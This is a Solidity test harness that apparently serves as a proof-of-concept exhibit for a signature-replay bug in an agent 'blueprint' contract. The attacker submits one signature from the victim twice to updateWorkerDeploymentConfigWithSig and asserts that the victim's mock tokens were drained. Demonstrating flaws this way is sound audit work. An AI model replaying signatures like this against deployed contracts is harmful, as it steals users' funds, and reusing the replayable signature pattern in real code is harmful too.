// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_391_L11_r1 is ExhibitHarness {
    uint256 private constant VICTIM_PK = 0xA11CE;
    address private victim;
    address private attacker;
    bytes32 private proj;
    bytes32 private req;

    string private constant PROPOSAL = "proposal";
    string private constant SERVER = "https://server";
    string private constant UPDATED = "updated-config";
    string private constant SIG_SERVER = "app.crestal.network";

    function _setup() private {
        victim = vm.addr(VICTIM_PK);
        attacker = address(0xB0B);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        proj = keccak256("proj");
        vm.prank(victim);
        req = blueprint.createAgentWithToken(
            proj, PROPOSAL, workerAddress, SERVER, address(mockToken)
        );
    }

    function _sign() private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(proj, UPDATED, SIG_SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        return abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        _setup();

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        bytes memory sig = _sign();
        uint256 beforeBal = mockToken.balanceOf(victim);

        vm.startPrank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), proj, req, UPDATED, sig
        );
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), proj, req, UPDATED, sig
        );
        vm.stopPrank();

        uint256 afterBal = mockToken.balanceOf(victim);
        assertEq(beforeBal - afterBal, 200e18, "replay did not drain victim funds");
    }
}
